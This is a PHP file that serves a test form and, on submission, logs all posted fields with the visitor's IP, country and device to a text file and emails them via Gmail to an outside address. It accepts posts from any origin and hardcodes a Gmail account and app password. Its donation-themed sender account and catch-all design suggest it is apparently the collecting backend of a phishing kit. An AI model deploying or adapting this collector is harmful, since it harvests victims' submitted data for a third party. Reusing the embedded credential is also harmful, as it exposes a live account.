<?php
// index.php + backend.php combined
// Shows test form on GET request
// Handles PHPMailer form submission on POST request

ini_set('display_errors', 0);
error_reporting(E_ALL);
date_default_timezone_set('Asia/Karachi');

// ---------- SHOW TEST FORM ----------
if (($_SERVER['REQUEST_METHOD'] ?? '') !== 'POST') {
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>PHP Mail Test Form</title>
<style>
body{
    font-family:Arial,Helvetica,sans-serif;
    background:#f4f4f4;
    margin:0;
    padding:40px;
}
.container{
    max-width:500px;
    margin:auto;
    background:#fff;
    padding:25px;
    border-radius:8px;
    box-shadow:0 2px 10px rgba(0,0,0,.1);
}
h2{
    margin-top:0;
}
input{
    width:100%;
    padding:12px;
    margin-bottom:15px;
    border:1px solid #ccc;
    border-radius:5px;
    box-sizing:border-box;
}
button{
    background:#1f6feb;
    color:#fff;
    border:none;
    padding:12px 20px;
    border-radius:5px;
    cursor:pointer;
    width:100%;
    font-size:16px;
}
button:hover{
    background:#1558c0;
}
</style>
</head>
<body>

<div class="container">
    <h2>PHP Mail Test Form</h2>

    <form method="POST" action="">
        <input type="text" name="first_name" placeholder="First Name" required>

        <input type="text" name="last_name" placeholder="Last Name" required>

        <input type="hidden" name="_subject" value="Test Form Submission">

        <button type="submit">Submit</button>
    </form>
</div>

</body>
</html>
<?php
exit;
}

// ---------- API RESPONSE ----------
header('Content-Type: application/json; charset=UTF-8');

// ---------- LOAD PHPMAILER ----------
require __DIR__ . '/PHPMailer/src/Exception.php';
require __DIR__ . '/PHPMailer/src/PHPMailer.php';
require __DIR__ . '/PHPMailer/src/SMTP.php';

use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;

// ---------- CORS ----------
function sendCORSHeaders(): void {
    header('Access-Control-Allow-Origin: *');
    header('Access-Control-Allow-Methods: POST, OPTIONS');
    header('Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With, Accept, Origin');
    header('Access-Control-Expose-Headers: Content-Type, Location');
    header('Access-Control-Max-Age: 86400');
    header('Access-Control-Allow-Credentials: false');
}
sendCORSHeaders();

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'OPTIONS') {
    http_response_code(200);
    echo json_encode([
        'success' => true,
        'message' => 'Preflight OK'
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

// ---------- HELPERS ----------
function jsonResponse(int $code, array $data): void {
    http_response_code($code);
    echo json_encode($data, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

function safeSubstr(string $value, int $start, int $length): string {
    if (function_exists('mb_substr')) {
        return mb_substr($value, $start, $length);
    }
    return substr($value, $start, $length);
}

function isAjaxLikeRequest(): bool {
    $xrw = strtolower($_SERVER['HTTP_X_REQUESTED_WITH'] ?? '');
    $accept = strtolower($_SERVER['HTTP_ACCEPT'] ?? '');
    $contentType = strtolower($_SERVER['CONTENT_TYPE'] ?? '');

    if ($xrw === 'xmlhttprequest') return true;
    if (strpos($accept, 'application/json') !== false) return true;
    if (strpos($contentType, 'application/json') !== false) return true;

    return false;
}

function finishSuccess(array $payload, string $redirectUrl = ''): void {
    if ($redirectUrl !== '' && !isAjaxLikeRequest()) {
        header('Content-Type: text/html; charset=UTF-8');
        header('Location: ' . $redirectUrl, true, 302);
        exit;
    }

    jsonResponse(200, $payload);
}

function finishError(int $code, array $payload, string $redirectUrl = ''): void {
    if ($redirectUrl !== '' && !isAjaxLikeRequest()) {
        $sep = (strpos($redirectUrl, '?') !== false) ? '&' : '?';
        header('Content-Type: text/html; charset=UTF-8');
        header('Location: ' . $redirectUrl . $sep . 'error=1', true, 302);
        exit;
    }

    jsonResponse($code, $payload);
}

function getClientIP(): string {
    $keys = [
        'HTTP_CF_CONNECTING_IP',
        'HTTP_X_REAL_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_CLIENT_IP',
        'REMOTE_ADDR'
    ];

    foreach ($keys as $key) {
        if (!empty($_SERVER[$key])) {
            $raw = explode(',', (string)$_SERVER[$key]);
            foreach ($raw as $ip) {
                $ip = trim($ip);
                if (filter_var($ip, FILTER_VALIDATE_IP)) {
                    return $ip;
                }
            }
        }
    }

    return '0.0.0.0';
}

function isPublicIP(string $ip): bool {
    return (bool) filter_var(
        $ip,
        FILTER_VALIDATE_IP,
        FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE
    );
}

function fetchUrl(string $url, int $timeout = 6): string|false {
    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_CONNECTTIMEOUT => $timeout,
            CURLOPT_TIMEOUT => $timeout,
            CURLOPT_SSL_VERIFYPEER => true,
            CURLOPT_SSL_VERIFYHOST => 2,
            CURLOPT_USERAGENT => 'Mozilla/5.0 PHP Form Handler'
        ]);
        $res = curl_exec($ch);
        curl_close($ch);
        return $res;
    }

    return false;
}

function getCountryByIP(string $ip): string {
    if (!$ip || $ip === '0.0.0.0') return 'Unknown Country';
    if (!isPublicIP($ip)) return 'Local/Private IP';

    $json = fetchUrl("https://api.country.is/" . rawurlencode($ip));

    if ($json) {
        $data = json_decode($json, true);

        if (!empty($data['country'])) {
            return (string) $data['country'];
        }
    }

    return 'Unknown Country';
}

function getDeviceType(string $ua): string {
    $ua = strtolower($ua);

    if (preg_match('/tablet|ipad/', $ua)) return 'Tablet';
    if (preg_match('/mobile|android|iphone|ipod/', $ua)) return 'Mobile';
    if (strpos($ua, 'windows') !== false) return 'Windows PC';
    if (strpos($ua, 'macintosh') !== false || strpos($ua, 'mac os') !== false) return 'Mac';
    if (strpos($ua, 'linux') !== false) return 'Linux PC';

    return 'Unknown Device';
}

function textSafe($s, int $len = 5000): string {
    if (is_array($s) || is_object($s)) {
        $s = json_encode($s, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    }

    $s = trim((string) $s);
    $s = preg_replace("/[\r\n\t]+/", " ", $s);
    $s = strip_tags($s);

    return safeSubstr($s, 0, $len);
}

function keySafe($k): string {
    $k = trim((string) $k);
    $k = preg_replace('/[^a-zA-Z0-9_\- .\[\]]+/', '', $k);
    $k = preg_replace('/\s+/', ' ', $k);
    return safeSubstr($k, 0, 120);
}

// ---------- REQUEST META ----------
$ip          = getClientIP();
$userAgent   = $_SERVER['HTTP_USER_AGENT'] ?? '';
$country     = getCountryByIP($ip);
$device      = getDeviceType($userAgent);
$timestamp   = date('Y-m-d H:i:s');

$postData = [];

foreach ($_POST as $k => $v) {
    $cleanKey = keySafe($k);
    $postData[$cleanKey] = textSafe($v);
}

if (empty($postData)) {
    finishError(400, [
        'success' => false,
        'error' => 'Missing form data'
    ]);
}

// ---------- LOG ----------
$plainMessage  = "=== New Form Submission ===\n";
$plainMessage .= "Timestamp: {$timestamp}\n";
$plainMessage .= "IP: {$ip}\n";
$plainMessage .= "Country: {$country}\n";
$plainMessage .= "Device: {$device}\n";
$plainMessage .= "User Agent: {$userAgent}\n";
$plainMessage .= "--------------------------\n";

foreach ($postData as $k => $v) {
    $plainMessage .= "{$k}: {$v}\n";
}

$plainMessage .= "==========================\n\n";

@file_put_contents(__DIR__ . '/munjijanuri.txt', $plainMessage, FILE_APPEND | LOCK_EX);

// ---------- EMAIL TABLE ----------
$tableRows = '';

foreach ($postData as $k => $v) {
    $tableRows .= '
    <tr>
        <td style="font-weight:bold;border-bottom:1px solid #eee;">' . htmlspecialchars($k) . '</td>
        <td style="border-bottom:1px solid #eee;">' . htmlspecialchars($v) . '</td>
    </tr>';
}

// ---------- EMAIL BODY ----------
$htmlBody = '
<html>
<body style="font-family:Arial;background:#f4f4f4;padding:20px;">
<div style="max-width:700px;margin:auto;background:#fff;padding:20px;border-radius:6px;">
<h2>New Form Submission</h2>

<table width="100%" cellpadding="10" cellspacing="0" style="border-collapse:collapse;">
' . $tableRows . '
</table>

<br>

<table width="100%" cellpadding="8" cellspacing="0" style="border-collapse:collapse;">
<tr><td><b>IP</b></td><td>' . htmlspecialchars($ip) . '</td></tr>
<tr><td><b>Country</b></td><td>' . htmlspecialchars($country) . '</td></tr>
<tr><td><b>Device</b></td><td>' . htmlspecialchars($device) . '</td></tr>
<tr><td><b>Timestamp</b></td><td>' . htmlspecialchars($timestamp) . '</td></tr>
</table>

</div>
</body>
</html>';

$altBody = $plainMessage;

// ---------- SMTP ----------
$smtpHost   = 'smtp.gmail.com';
$smtpPort   = 465;
$smtpUser   = 'help.donate.with.us@gmail.com';
$smtpPass   = 'twwl sfel aewk jtlq';

$mail = new PHPMailer(true);

try {

    $mail->isSMTP();
    $mail->Host       = $smtpHost;
    $mail->SMTPAuth   = true;
    $mail->Username   = $smtpUser;
    $mail->Password   = $smtpPass;
    $mail->SMTPSecure = PHPMailer::ENCRYPTION_SMTPS;
    $mail->Port       = $smtpPort;
    $mail->CharSet    = 'UTF-8';

    $mail->setFrom($smtpUser, 'Complete Process');

    $mail->addAddress('cookiya8@gmail.com');

    $mail->Subject = 'New Form Submission';

    $mail->isHTML(true);
    $mail->Body    = $htmlBody;
    $mail->AltBody = $altBody;

    $mail->send();

    @file_put_contents(
        __DIR__ . '/mail_error_log.txt',
        date('c') . " MAIL SENT OK\n",
        FILE_APPEND
    );

    finishSuccess([
        'success' => true,
        'message' => 'Email sent successfully'
    ]);

} catch (Exception $e) {

    @file_put_contents(
        __DIR__ . '/mail_error_log.txt',
        date('c') . " ERROR: " . $mail->ErrorInfo . "\n",
        FILE_APPEND
    );

    finishError(500, [
        'success' => false,
        'error' => 'Failed to send email',
        'detail' => $mail->ErrorInfo
    ]);
}
?>